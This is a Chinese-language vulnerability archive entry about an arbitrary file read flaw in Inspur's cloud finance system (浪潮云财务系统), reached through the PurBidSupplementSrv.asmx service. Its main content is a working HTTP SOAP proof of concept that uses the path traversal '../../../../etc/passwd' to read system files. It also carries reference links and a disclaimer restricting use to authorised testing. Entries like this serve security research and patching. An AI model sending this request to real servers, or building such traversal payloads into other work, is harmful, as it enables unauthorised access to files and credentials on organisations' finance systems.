---
title: 浪潮云财务系统 PurBidSupplementSrv.asmx 任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件或目录访问
vendor: 浪潮
product: 浪潮云财务系统
published: '2025-09-25'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1971114640675049472
biupoc_url: https://poc.biu.life/ti/Jza9gOxQQJjmpf8uNLwkNKXJe2P1euhhEg37SvL8EhmxOBA1-NZtLfELSz9wiFZzHQMaUAVsrRPiA8eKaFTYt3SrK5NDQGu_8zZNkzHbmrqpIpsxZ4HEw2Qm45_2fyzslDk
references:
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://nosec.org/m/share/5891.html
- https://www.gm7.org/archives/32778
- https://cn-sec.com/archives/tag/asmx/page/2
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://github.com/eeeeeeeeee-code/POC
- https://sxksec.cn/2025/02/27/lou-dong-zhi-shi-ku/lang-chao-yun-cai-wu-xi-tong-uploadlistfile-cun-zai-ren-yi-wen-jian-shang-chuan-lou-dong/
---

# 浪潮云财务系统 PurBidSupplementSrv.asmx 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Jza9gOxQQJjmpf8uNLwkNKXJe2P1euhhEg37SvL8EhmxOBA1-NZtLfELSz9wiFZzHQMaUAVsrRPiA8eKaFTYt3SrK5NDQGu_8zZNkzHbmrqpIpsxZ4HEw2Qm45_2fyzslDk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件或目录访问
- **影响产品**：浪潮云财务系统
- **收录日期**：2025-09-25
- **PoC 状态**：Public

## 描述

浪潮云财务系统 PurBidSupplementSrv.asmx 任意文件读取漏洞

## PoC

```http
POST /cwbase/service/cepp/PurBidSupplementSrv.asmx HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 296
Content-Type: application/soap+xml; charset=utf-8
User-Agent: Mozilla/5.0 (Mac OS X 13_2) AppleWebKit/537.36 (KHTML, like Gecko) Edge/109.0 Safari/537.36

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:web="http://webservice.example.com/">
  <soapenv:Header/>
  <soapenv:Body>
    <web:GetFile>
      <web:FileName>../../../../etc/passwd</web:FileName>
    </web:GetFile>
  </soapenv:Body>
</soapenv:Envelope>
```

独立文件：[`pocs/2025/2025_浪潮云财务系统-purbidsupplementsrv-asmx-任意文件读取漏洞.http`](../../pocs/2025/2025_浪潮云财务系统-purbidsupplementsrv-asmx-任意文件读取漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1971114640675049472
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://nosec.org/m/share/5891.html
- https://www.gm7.org/archives/32778
- https://cn-sec.com/archives/tag/asmx/page/2
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://github.com/eeeeeeeeee-code/POC
- https://sxksec.cn/2025/02/27/lou-dong-zhi-shi-ku/lang-chao-yun-cai-wu-xi-tong-uploadlistfile-cun-zai-ren-yi-wen-jian-shang-chuan-lou-dong/
